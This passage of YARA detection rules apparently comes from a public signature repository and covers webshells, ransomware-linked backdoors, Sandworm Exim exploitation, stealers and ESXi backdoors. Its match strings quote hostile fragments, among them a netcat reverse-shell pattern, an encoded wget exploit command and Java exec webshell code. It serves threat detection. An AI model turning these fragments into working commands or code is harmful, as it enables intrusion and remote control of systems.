		1 of them
}

rule SIGNATURE_BASE_WEBSHELL_ASPX_Xsltransform_Aug21 : FILE
{
	meta:
		description = "Detects an ASPX webshell utilizing XSL Transformations"
		author = "Max Altgelt"
		id = "44254084-a717-59e6-a3ac-eca3c1c864a8"
		date = "2020-02-23"
		modified = "2023-12-05"
		reference = "https://gist.github.com/JohnHammond/cdae03ca5bc2a14a735ad0334dcb93d6"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/webshell_xsl_transform.yar#L1-L19"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "3ac0b50adc4c56769d0248e213e9426a22e0f5086bf081da57f835ff1c77b716"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$csharpshell = "Language=\"C#\"" nocase
		$x1 = "<root>1</root>"
		$x2 = ".LoadXml(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("
		$s1 = "XsltSettings.TrustedXslt"
		$s2 = "Xml.XmlUrlResolver"
		$s3 = "FromBase64String(Request[\""

	condition:
		filesize < 500KB and $csharpshell and ( 1 of ( $x* ) or all of ( $s* ) )
}

rule SIGNATURE_BASE_MAL_Python_Backdoor_Script_Nov23 : CVE_2023_4966 FILE
{
	meta:
		description = "Detects a trojan (written in Python) that communicates with c2 - was seen being used by LockBit 3.0 affiliates exploiting CVE-2023-4966"
		author = "X__Junior"
		id = "861f9ce3-3c54-5c56-b50b-2b7536783f6e"
		date = "2023-11-23"
		modified = "2023-12-05"
		reference = "https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-325a"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_ransom_lockbit_citrixbleed_nov23.yar#L56-L71"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "906602ea3c887af67bcb4531bbbb459d7c24a2efcb866bcb1e3b028a51f12ae6"
		logic_hash = "b336f6438a420af49b1b0144039f1051f12c0c54f77a94e2f947f71d1f6230b3"
		score = 80
		quality = 85
		tags = "CVE-2023-4966, FILE"

	strings:
		$s1 = "port = 443 if \"https\"" ascii
		$s2 = "winrm.Session basic error" ascii
		$s3 = "Windwoscmd.run_cmd(str(cmd))" ascii

	condition:
		filesize < 50KB and all of them
}

rule SIGNATURE_BASE_APT_RANSOM_Lockbit_Forensicartifacts_Nov23
{
	meta:
		description = "Detects patterns found in Lockbit TA attacks exploiting Citrixbleed vulnerability CVE 2023-4966"
		author = "Florian Roth"
		id = "04bde599-2a5b-5a33-a6f1-67d57a564946"
		date = "2023-11-22"
		modified = "2023-12-05"
		reference = "https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-325a"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_ransom_lockbit_citrixbleed_nov23.yar#L73-L86"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "6ba1d47e2cac72143c4612c420777024f114afc007c7b15251a58819654aeff1"
		score = 75
		quality = 85
		tags = ""

	strings:
		$x1 = "taskkill /f /im sqlwriter.exe /im winmysqladmin.exe /im w3sqlmgr.exe"
		$x2 = " 1> \\\\127.0.0.1\\admin$\\__"

	condition:
		1 of ( $x* )
}

rule SIGNATURE_BASE_LOG_Proxynotshell_POC_CVE_2022_41040_Nov22 : CVE_2022_41040 CVE_2022_41082
{
	meta:
		description = "Detects logs generated after a successful exploitation using the PoC code against CVE-2022-41040 and CVE-2022-41082 (aka ProxyNotShell) in Microsoft Exchange servers"
		author = "Florian Roth (Nextron Systems)"
		id = "1e47d124-3103-5bf5-946f-b1bb69ff2c8e"
		date = "2022-11-17"
		modified = "2023-12-05"
		reference = "https://github.com/testanull/ProxyNotShell-PoC"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/vuln_proxynotshell_cve_2022_41040.yar#L2-L20"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "7f91502fd9c59180970fc4253134582b44ba318db03ef4eb575257b2f3818d94"
		score = 70
		quality = 85
		tags = "CVE-2022-41040, CVE-2022-41082"

	strings:
		$aa1 = " POST " ascii wide
		$aa2 = " GET " ascii wide
		$ab1 = " 200 " ascii wide
		$s01 = "/autodiscover.json x=a" ascii wide
		$s02 = "/autodiscover/admin@localhost/" ascii wide

	condition:
		1 of ( $aa* ) and $ab1 and 1 of ( $s* )
}

rule SIGNATURE_BASE_APT_Sandworm_Keywords_May20_1 : CVE_2019_10149 FILE
{
	meta:
		description = "Detects commands used by Sandworm group to exploit critical vulernability CVE-2019-10149 in Exim"
		author = "Florian Roth (Nextron Systems)"
		id = "e0d4e90e-5547-5487-8d0c-a141d88fff7c"
		date = "2020-05-28"
		modified = "2023-12-05"
		reference = "https://media.defense.gov/2020/May/28/2002306626/-1/-1/0/CSA%20Sandworm%20Actors%20Exploiting%20Vulnerability%20in%20Exim%20Transfer%20Agent%2020200528.pdf"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_sandworm_exim_expl.yar#L2-L15"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "9f9a81ff0c576f05ac063eaca7a5882dbdb09c9a0778610cca2864636a00efce"
		score = 75
		quality = 85
		tags = "CVE-2019-10149, FILE"

	strings:
		$x1 = "MAIL FROM:<$(run("
		$x2 = "exec\\x20\\x2Fusr\\x2Fbin\\x2Fwget\\x20\\x2DO\\x20\\x2D\\x20http"

	condition:
		filesize < 8000KB and 1 of them
}

rule SIGNATURE_BASE_APT_Sandworm_SSH_Key_May20_1 : FILE
{
	meta:
		description = "Detects SSH key used by Sandworm on exploited machines"
		author = "Florian Roth (Nextron Systems)"
		id = "ea2968b8-7ae4-56b8-9547-816c5e37c50a"
		date = "2020-05-28"
		modified = "2023-12-05"
		reference = "https://media.defense.gov/2020/May/28/2002306626/-1/-1/0/CSA%20Sandworm%20Actors%20Exploiting%20Vulnerability%20in%20Exim%20Transfer%20Agent%2020200528.pdf"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_sandworm_exim_expl.yar#L17-L31"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "dc074464e50502459038ac127b50b8c68ed52817a61c2f97f0add33447c8f730"
		hash = "538d713cb47a6b5ec6a3416404e0fc1ebcbc219a127315529f519f936420c80e"
		logic_hash = "23a43849dfaa80bad2ca4f46b53181b3a4855ee89673ae9b658c854069b9aaa9"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$x1 = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC2q/NGN/brzNfJiIp2zswtL33tr74pIAjMeWtXN1p5Hqp5fTp058U1EN4NmgmjX0KzNjjV"

	condition:
		filesize < 1000KB and 1 of them
}

rule SIGNATURE_BASE_APT_Sandworm_SSHD_Config_Modification_May20_1 : FILE
{
	meta:
		description = "Detects ssh config entry inserted by Sandworm on compromised machines"
		author = "Florian Roth (Nextron Systems)"
		id = "dd60eeb7-3d4b-5a6a-8054-50c617ee8c73"
		date = "2020-05-28"
		modified = "2023-12-05"
		reference = "https://media.defense.gov/2020/May/28/2002306626/-1/-1/0/CSA%20Sandworm%20Actors%20Exploiting%20Vulnerability%20in%20Exim%20Transfer%20Agent%2020200528.pdf"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_sandworm_exim_expl.yar#L33-L49"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "dc074464e50502459038ac127b50b8c68ed52817a61c2f97f0add33447c8f730"
		hash = "538d713cb47a6b5ec6a3416404e0fc1ebcbc219a127315529f519f936420c80e"
		logic_hash = "5775588b3a9d44e9eb2c8ef0f50351d7e3b06f1005f669775fae7187900d5999"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$x1 = "AllowUsers mysql_db" ascii
		$a1 = "ListenAddress" ascii fullword

	condition:
		filesize < 10KB and all of them
}

rule SIGNATURE_BASE_APT_Sandworm_Initfile_May20_1 : FILE
{
	meta:
		description = "Detects mysql init script used by Sandworm on compromised machines"
		author = "Florian Roth (Nextron Systems)"
		id = "0bd613e3-6bd4-5cec-bc0d-2bdb83caf142"
		date = "2020-05-28"
		modified = "2023-12-05"
		reference = "https://media.defense.gov/2020/May/28/2002306626/-1/-1/0/CSA%20Sandworm%20Actors%20Exploiting%20Vulnerability%20in%20Exim%20Transfer%20Agent%2020200528.pdf"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_sandworm_exim_expl.yar#L51-L66"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "dc074464e50502459038ac127b50b8c68ed52817a61c2f97f0add33447c8f730"
		hash = "538d713cb47a6b5ec6a3416404e0fc1ebcbc219a127315529f519f936420c80e"
		logic_hash = "989f37069820d9ecf67dc71e4761a7cde2c1adf8db40b5f8a47e9c610ddec2e6"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$s1 = "GRANT ALL PRIVILEGES ON * . * TO 'mysqldb'@'localhost';" ascii
		$s2 = "CREATE USER 'mysqldb'@'localhost' IDENTIFIED BY '" ascii fullword

	condition:
		filesize < 10KB and all of them
}

rule SIGNATURE_BASE_APT_Sandworm_User_May20_1 : FILE
{
	meta:
		description = "Detects user added by Sandworm on compromised machines"
		author = "Florian Roth (Nextron Systems)"
		id = "ada549a4-abcc-5c0a-9601-75631e78c835"
		date = "2020-05-28"
		modified = "2023-12-05"
		reference = "https://media.defense.gov/2020/May/28/2002306626/-1/-1/0/CSA%20Sandworm%20Actors%20Exploiting%20Vulnerability%20in%20Exim%20Transfer%20Agent%2020200528.pdf"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_sandworm_exim_expl.yar#L68-L84"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "dc074464e50502459038ac127b50b8c68ed52817a61c2f97f0add33447c8f730"
		hash = "538d713cb47a6b5ec6a3416404e0fc1ebcbc219a127315529f519f936420c80e"
		logic_hash = "d052792a674dfa2d93a048b550ea085c3b9225662fdb09bf4a602093b0527e38"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$s1 = "mysql_db:x:" ascii
		$a1 = "root:x:"
		$a2 = "daemon:x:"

	condition:
		filesize < 4KB and all of them
}

rule SIGNATURE_BASE_SUSP_Katz_Log_May25 : FILE
{
	meta:
		description = "Detects log file that contains system reconnaissance data, seen being generated by Katz stealer"
		author = "MalGamy"
		id = "be56f0ae-e444-569e-95d7-edccf4c6dd2b"
		date = "2025-05-20"
		modified = "2026-05-15"
		reference = "Internal Research"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/mal_katz_stealer.yar#L45-L66"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "1ac196ac6393d786618c944a7ab77fb189a6b4ba00af5c0f987c3dc65876c060"
		hash = "ad76e2727469525dec7e56977589dd250ca57a29b8b0d42cd5c42e536c285241"
		hash = "e1a0d6929662bcbc9e5e0827cb8b6d7818088e996cf971d2a4a1c1ca4208e533"
		hash = "b10796c41e1cec7c84a3c68bfcaa7b20f49b620d1c94304a6b3ed73471fa9031"
		hash = "5a984e2e308fe84e4e2071dd877772361719ba0217c2c23da79dbb82dc15eac8"
		logic_hash = "847ab8f9a7abf260f4185d41ae9cb9af40c28726338ff2306a75d2160ae61f03"
		score = 65
		quality = 85
		tags = "FILE"

	strings:
		$s1 = "Motherboard Manufacturer:" ascii
		$s2 = "===== System Information =====" ascii
		$s3 = "Volume Name:" ascii
		$s4 = "Desktop Hostname:" ascii

	condition:
		filesize < 50KB and 3 of them
}

rule SIGNATURE_BASE_MAL_NET_Katz_Stealer_Loader_May25
{
	meta:
		description = "Detects .NET based Katz stealer loader"
		author = "Jonathan Peters (cod3nym)"
		id = "c3d33818-66a1-51d9-9bcd-d8d255f96881"
		date = "2025-05-21"
		modified = "2026-05-15"
		reference = "Internal Research"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/mal_katz_stealer.yar#L68-L88"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "0df13fd42fb4a4374981474ea87895a3830eddcc7f3bd494e76acd604c4004f7"
		logic_hash = "1922520d8c34660a0afff2f552ef0d1c6ec093fb10a00816e0216f574b686221"
		score = 80
		quality = 85
		tags = ""

	strings:
		$x = "ExecutarMetodoVAI" ascii
		$s1 = "VirtualMachineDetector" ascii
		$s2 = "Wow64SetThreadContext_API" ascii
		$s3 = "nomedoarquivo" ascii
		$s4 = { 65 78 74 65 6E C3 A7 61 6F 00 }
		$s5 = "payloadBuffer" ascii
		$s6 = "caminhovbs" ascii

	condition:
		3 of ( $s* ) or $x
}

rule SIGNATURE_BASE_MAL_Shellcode_Loader_Apr23
{
	meta:
		description = "Detects Shellcode loader as seen being used by Gopuram backdoor"
		author = "X__Junior (Nextron Systems)"
		id = "363b67d6-9cac-513d-a545-1f256667bab8"
		date = "2023-04-03"
		modified = "2023-12-05"
		reference = "https://securelist.com/gopuram-backdoor-deployed-through-3cx-supply-chain-attack/109344/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_mal_gopuram_apr23.yar#L3-L18"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "6ce5b6b4cdd6290d396465a1624d489c7afd2259a4d69b73c6b0ba0e5ad4e4ad"
		hash = "b56279136d816a11cf4db9fc1b249da04b3fa3aef4ba709b20cdfbe572394812"
		logic_hash = "e4e423158757c80b5e4e77f6a343323a87798c6697cf6a832aa01a146712b250"
		score = 80
		quality = 85
		tags = ""

	strings:
		$op1 = { 41 C1 CB 0D 0F BE 03 48 FF C3 44 03 D8 80 7B ?? 00 75 ?? 41 8D 04 13 3B C6 74 }
		$op2 = { B9 49 F7 02 78 4C 8B E8 E8 ?? ?? ?? ?? B9 58 A4 53 E5 48 89 44 24 ?? E8 ?? ?? ?? ?? B9 10 E1 8A C3 48 8B F0 E8 ?? ?? ?? ?? B9 AF B1 5C 94 48 89 44 24 ?? E8 }

	condition:
		all of them
}

rule SIGNATURE_BASE_WEBSHELL_G_APT_Backdoorwebshell_SLAYSTYLE_1 : FILE
{
	meta:
		description = "Detects webshell used by APT group UNC5221 (China Nexus)"
		author = "Google Threat Intelligence Group (GTIG) (modified by Florian Roth)"
		id = "6d3dfb91-a14b-5420-b17b-c6d65c94fc53"
		date = "2025-09-25"
		modified = "2026-05-15"
		reference = "https://cloud.google.com/blog/topics/threat-intelligence/brickstorm-espionage-campaign"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_cn_brickstorm_sep25.yar#L98-L117"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "7a56238218e60a69049f5d9c756df4fb6f0de772fbc437a14c5db7192f971be6"
		score = 75
		quality = 83
		tags = "FILE"

	strings:
		$str1_alt = "=request.getParameter(\""
		$str2 = "=new String(java.util.Base64.getDecoder().decode(" ascii wide nocase
		$str21_alt = "={\"/bin/sh\",\"-c\"," ascii
		$str3 = "= Runtime.getRuntime().exec(" ascii
		$str4 = "java.io.InputStream" ascii
		$str5 = "java.util.Base64.getEncoder().encodeToString(org.apache.commons.io.IOUtils.toByteArray(" ascii

	condition:
		filesize < 5MB and all of them
}

rule SIGNATURE_BASE_MAL_G_Backdoor_BRICKSTEAL_1 : FILE
{
	meta:
		description = "Detects backdoor BRICKSTEAL used by APT group UNC5221 (China Nexus)"
		author = "Google Threat Intelligence Group (GTIG) (modified by Florian Roth)"
		id = "2457d600-d9dd-504f-baa3-699ec5c61eae"
		date = "2025-09-25"
		modified = "2026-05-15"
		reference = "https://cloud.google.com/blog/topics/threat-intelligence/brickstorm-espionage-campaign"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_cn_brickstorm_sep25.yar#L137-L153"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "27413b63eae84d95cf0ca920e9ac1daba200281ecc32cc9922c0e7850c7f0571"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$str1 = "comvmware"
		$str2 = "abcdABCD1234!@#$"
		$str3 = "ads.png"
		$str4 = "User-Agent"
		$str5 = "com/vmware/"

	condition:
		all of them and filesize < 10KB
}

rule SIGNATURE_BASE_MAL_G_Dropper_BRICKSTEAL_1
{
	meta:
		description = "Detects backdoor BRICKSTEAL dropper used by APT group UNC5221 (China Nexus)"
		author = "Google Threat Intelligence Group (GTIG) (modified by Florian Roth)"
		id = "c96eeeb0-ccb4-572c-80b5-638ce3bb51a9"
		date = "2025-09-25"
		modified = "2026-05-15"
		reference = "https://cloud.google.com/blog/topics/threat-intelligence/brickstorm-espionage-campaign"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_cn_brickstorm_sep25.yar#L155-L173"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "5ed68f17ba8ac0c7ba02f9111f083244181332c71ed43b4cd5582baee493c98d"
		score = 75
		quality = 85
		tags = ""

	strings:
		$str1 = "Base64.getDecoder().decode"
		$str2 = "Thread.currentThread().getContextClassLoader()"
		$str3 = ".class.getDeclaredMethod"
		$str4 = "byte[].class"
		$str5 = "method.invoke"
		$str6 = "filterClass.newInstance()"
		$str7 = "/websso/SAML2/SSO/*"

	condition:
		all of them
}

rule SIGNATURE_BASE_MAL_G_Dropper_BRICKSTEAL_2
{
	meta:
		description = "Detects backdoor BRICKSTEAL dropper used by APT group UNC5221 (China Nexus)"
		author = "Google Threat Intelligence Group (GTIG) (modified by Florian Roth)"
		id = "8139f8c0-4c18-51bd-bf23-8c4cdc3fd555"
		date = "2025-09-25"
		modified = "2026-05-15"
		reference = "https://cloud.google.com/blog/topics/threat-intelligence/brickstorm-espionage-campaign"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_cn_brickstorm_sep25.yar#L175-L193"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "e1bdcc59259b2bf476b873a9f94b9296efc7720d83fba04f6569217019ae3af8"
		score = 75
		quality = 85
		tags = ""

	strings:
		$str1_alt = "(Class<?>) method.invoke(" ascii wide
		$str2 = "(\"yv66vg" ascii wide
		$str3 = "request.getSession().getServletContext" ascii wide
		$str4 = ".getClass().getDeclaredField(" ascii wide
		$str5 = "new FilterDef();" ascii wide
		$str6 = "new FilterMap();" ascii wide

	condition:
		all of them
}

rule SIGNATURE_BASE_MAL_CRIME_Unknown_ISO_Jun21_1 : ISO POWERSHELL LNK FILE
{
	meta:
		description = "Triggers on ISO files that mimick NOBELIUM TTPs, but uses LNK files that call powershell instead."
		author = "Nils Kuhnert"
		id = "73a1fc44-45c4-5253-b81d-fa6686dc0644"
		date = "2021-06-04"
		modified = "2023-12-05"
		reference = "https://github.com/Neo23x0/signature-base"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/mal_crime_unknown.yar#L35-L50"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "425dbed047dd2ce760d0848ebf7ad04b1ca360f111d557fc7bf657ae89f86d36"
		hash = "f6944b6bca627e219d9c5065f214f95eb2226897a3b823b645d0fd78c281b149"
		hash = "14d70a8bdd64e9a936c2dc9caa6d4506794505e0e3870e3a25d9d59bcafb046e"
		hash = "9b2ca8eb6db34b07647a74171a5ff4c0a2ca8000da9876ed2db6361958c5c080"
		logic_hash = "49b61f498d3f4ee249d9687277e581a39e08ebb4e1a293170058fb5f770bde1f"
		score = 75
		quality = 85
		tags = "ISO, POWERSHELL, LNK, FILE"

	strings:
		$uid = "S-1-5-21-1437133880-1006698037-385855442-1004" wide
		$magic = "CD001" ascii

	condition:
		filesize < 5MB and all of them
}

rule SIGNATURE_BASE_APT_PS1_Sysaid_EXPL_Forensicartifacts_Nov23_1 : SCRIPT CVE_2023_47246
{
	meta:
		description = "Detects forensic artifacts found in attacks on SysAid on-prem software exploiting CVE-2023-47246"
		author = "Florian Roth"
		id = "df7997d3-9309-58b3-8cd7-de9fea36d3c7"
		date = "2023-11-09"
		modified = "2023-12-05"
		reference = "https://www.sysaid.com/blog/service-desk/on-premise-software-security-vulnerability-notification"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_sysaid_cve_2023_47246.yar#L2-L15"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "85efeea88961ca99b22004726d88efc46c748273b9a0b3be674f4cbb12cd3dd1"
		score = 85
		quality = 85
		tags = "SCRIPT, CVE-2023-47246"

	strings:
		$x1 = "if ($s -match '^(Sophos).*\\.exe\\s') {echo $s; $bp++;}" ascii wide
		$x2 = "$s=$env:SehCore;$env:SehCore=\"\";Invoke-Expression $s;" ascii wide

	condition:
		1 of them
}

rule SIGNATURE_BASE_MAL_Grace_Dec22
{
	meta:
		description = "Detects Grace (aka FlawedGrace and GraceWire) RAT"
		author = "X__Junior"
		id = "fc2214dc-f1e5-52d7-a9de-88709a03b04e"
		date = "2022-12-13"
		modified = "2023-12-05"
		reference = "https://blog.talosintelligence.com/breaking-the-silence-recent-truebot-activity/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_sysaid_cve_2023_47246.yar#L40-L59"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "a66df3454b8c13f1b92d8b2cf74f5bfcdedfbff41a5e4add62e15277d14dd169"
		hash = "e113a8df3c4845365f924bacf10c00bcc5e17587a204b640852dafca6db20404"
		logic_hash = "8276662dadfa2f8e07dd7882a60e55bd22ecf1f8f66a09940f16236598646560"
		score = 70
		quality = 85
		tags = ""

	strings:
		$sa1 = "Grace finalized, no more library calls allowed." ascii
		$sa2 = "Socket forcibly closed due to no response to DISCONNECT signal from other side, worker id(%d)" ascii
		$sa3 = "AVWireCleanupThread" ascii
		$sa4 = "AVTunnelClientDirectIO" ascii
		$sa5 = "AVGraceTunnelWriteThread" ascii
		$sa6 = "AVGraceTunnelClientDirectIO" ascii

	condition:
		2 of them
}

rule SIGNATURE_BASE_Crowdstrike_SUNSPOT_01 : ARTIFACT STELLARPARTICLE SUNSPOT FILE
{
	meta:
		description = "Detects RC4 and AES key encryption material in SUNSPOT"
		author = "(c) 2021 CrowdStrike Inc."
		id = "2a2a5cfc-d059-5942-bd70-c3169e9ceb45"
		date = "2021-01-08"
		modified = "2023-12-05"
		reference = "https://www.crowdstrike.com/blog/sunspot-malware-technical-analysis/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_sunspot.yar#L1-L21"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "660e955c22a9f02e952677f7a38da04e2ec369a1f68658bc261063e830dea180"
		score = 75
		quality = 85
		tags = "ARTIFACT, STELLARPARTICLE, SUNSPOT, STELLARPARTICLE, FILE"
		version = "202101081448"
		actor = "StellarParticle"
		malware_family = "SUNSPOT"

	strings:
		$key = {fc f3 2a 83 e5 f6 d0 24 a6 bf ce 88 30 c2 48 e7}
		$iv = {81 8c 85 49 b9 00 06 78 0b e9 63 60 26 64 b2 da}

	condition:
		all of them and filesize < 32MB
}

rule SIGNATURE_BASE_Crowdstrike_SUNSPOT_02 : ARTIFACT STELLARPARTICLE SUNSPOT FILE
{
	meta:
		description = "Detects mutex names in SUNSPOT"
		author = "(c) 2021 CrowdStrike Inc."
		id = "9ecb89e6-475b-5961-8a67-136a0274e1c7"
		date = "2021-01-08"
		modified = "2023-12-05"
		reference = "https://www.crowdstrike.com/blog/sunspot-malware-technical-analysis/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_sunspot.yar#L23-L43"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "b5a528e76108f721e0508f1a7182f00c04dc55ec9b0aaece30986828921dafcc"
		score = 75
		quality = 85
		tags = "ARTIFACT, STELLARPARTICLE, SUNSPOT, STELLARPARTICLE, FILE"
		version = "202101081448"
		actor = "StellarParticle"
		malware_family = "SUNSPOT"

	strings:
		$mutex_01 = "{12d61a41-4b74-7610-a4d8-3028d2f56395}" wide ascii
		$mutex_02 = "{56331e4d-76a3-0390-a7ee-567adf5836b7}" wide ascii

	condition:
		any of them and filesize < 10MB
}

rule SIGNATURE_BASE_VULN_PHP_Hack_Backdoored_Zlib_Zerodium_Mar21_1 : FILE
{
	meta:
		description = "Detects backdoored PHP zlib version"
		author = "Florian Roth (Nextron Systems)"
		id = "5e0ab8f8-776a-52b0-b5be-ff1d34bccfd1"
		date = "2021-03-29"
		modified = "2023-12-05"
		reference = "https://www.bleepingcomputer.com/news/security/phps-git-server-hacked-to-add-backdoors-to-php-source-code/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/vul_php_zlib_backdoor.yar#L2-L15"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "74bfd9e12cb7671cde953d361a2adeb9388edd9b2aab0f9ce04dce0d433561dc"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$x1 = "REMOVETHIS: sold to zerodium, mid 2017" fullword ascii
		$x2 = "HTTP_USER_AGENTT" ascii fullword

	condition:
		filesize < 3000KB and all of them
}

rule SIGNATURE_BASE_APT_PY_Esxi_Backdoor_Dec22 : FILE
{
	meta:
		description = "Detects Python backdoor found on ESXi servers"
		author = "Florian Roth"
		id = "f0a3b9b9-0031-5d9f-97f8-70f83863ee63"
		date = "2022-12-14"
		modified = "2023-12-05"
		reference = "https://blogs.juniper.net/en-us/threat-research/a-custom-python-backdoor-for-vmware-esxi-servers"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/mal_ransom_esxi_attacks_feb23.yar#L58-L71"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "86b628f007720aa706c30d91e845d867ed481d1e99bcc9315c84a4e0b7b1b2a6"
		score = 85
		quality = 85
		tags = "FILE"

	strings:
		$x1 = "cmd = str(base64.b64decode(encoded_cmd), " ascii
		$x2 = "sh -i 2>&1 | nc %s %s > /tmp/" ascii

	condition:
		filesize < 10KB and 1 of them or all of them
}

rule SIGNATURE_BASE_APT_SH_Esxi_Backdoor_Dec22 : FILE
{
	meta:
		description = "Detects malicious script found on ESXi servers"
		author = "Florian Roth"
		id = "983ac20c-2e61-5365-8849-b3aeb999f909"
		date = "2022-12-14"
		modified = "2023-12-05"
		reference = "https://blogs.juniper.net/en-us/threat-research/a-custom-python-backdoor-for-vmware-esxi-servers"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/mal_ransom_esxi_attacks_feb23.yar#L73-L87"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "155a90a6c55b99285555634d91a66fca9c7e7297f05314fa4d6ce1d84257ee11"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$x1 = "mv /bin/hostd-probe.sh /bin/hostd-probe.sh.1" ascii fullword
		$x2 = "/bin/nohup /bin/python -u /store/packages/vmtools.py" ascii
		$x3 = "/bin/rm /bin/hostd-probe.sh.1"

	condition:
		filesize < 10KB and 1 of them
}

